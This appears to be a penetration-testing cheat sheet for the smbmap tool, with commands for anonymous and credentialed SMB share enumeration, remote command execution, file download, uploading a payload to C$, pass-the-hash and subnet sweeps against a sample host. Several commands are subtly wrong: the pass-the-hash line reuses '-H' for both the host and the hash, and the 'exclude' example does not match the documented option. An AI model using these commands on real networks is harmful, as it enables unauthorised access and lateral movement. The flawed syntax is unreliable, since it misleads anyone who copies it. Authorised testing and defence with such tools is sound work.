# Introduction
+ smbmap enumerates SMB share permissions and CLI-accessible content across a host or a whole subnet — read / write / NO ACCESS at a glance.
+ Can list directories recursively, download or upload files, run commands (via psexec), and even pass NTLM hashes.
+ The fastest way to answer "which shares can I actually touch?" after grabbing any credential.

# Commands
1. **Anonymous enumeration first — see what this host exposes:**
```bash
$ smbmap -H 192.168.1.10 -u null -p ''
```
+ username `null` triggers anonymous bind.

2. **Enumerate with credentials:**
```bash
$ smbmap -H 192.168.1.10 -u user -p 'Passw0rd!' -d corp.local
```

3. **Recursively list a share's files (-r or --depth):**
```bash
$ smbmap -H 192.168.1.10 -u user -p 'Passw0rd!' -r DOWNLOADS
$ smbmap -H 192.168.1.10 -u user -p 'Passw0rd!' --depth 3
```

4. **Execute a command remotely when the C$ share is writable:**
```bash
$ smbmap -H 192.168.1.10 -u admin -p 'Passw0rd!' -x 'ipconfig /all'
```

5. **Download or upload files over SMB:**
```bash
$ smbmap -H 192.168.1.10 -u user -p 'Passw0rd!' --download 'C$\Users\user\Desktop\*'
$ smbmap -H 192.168.1.10 -u user -p 'Passw0rd!' --upload /opt/payload.exe 'C$\Temp\pay.exe'
```

6. **Pass-the-hash and domain sweeps:**
```bash
$ smbmap -H 192.168.1.10 -u admin -H 'aad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0'
$ smbmap --host-file hosts.txt -u user -p 'Passw0rd!'
```

7. **Exclude admin shares and filter results:**
```bash
$ smbmap -H 192.168.1.10 -u user -p 'Passw0rd!' -x '' -e
```

## Options
+ *-H / --host-file* : target IP or a file with one host per line.
+ *-u / -p / -d*     : username / password / domain.
+ *-r, -R*           : recursive listing of one share or all shares.
+ *-x*               : run a command via psexec-style execution.
+ *--download* / *--upload* : pull / push files through the authenticated share.
+ *--depth*          : cap recursion level (to avoid exploding on huge shares).
+ *--exclude*        : skip specific shares, e.g. `--exclude C$` for admin defaults.

## Notes
+ On Kali: `apt install smbmap`; on Arch it is in the official repos (`sudo pacman -S smbmap`).
+ Requires impacket on many builds (`pip install impacket`).
+ Great first step before `crackmapexec --shares` because it produces cleaner permission tables.
+ Combine with `nmap -p 445 --script smb-enum-shares.nse` for a nmap-only alternative.
+ Careful with `--download '*'` on huge shares — use `--depth` or scope to directories.
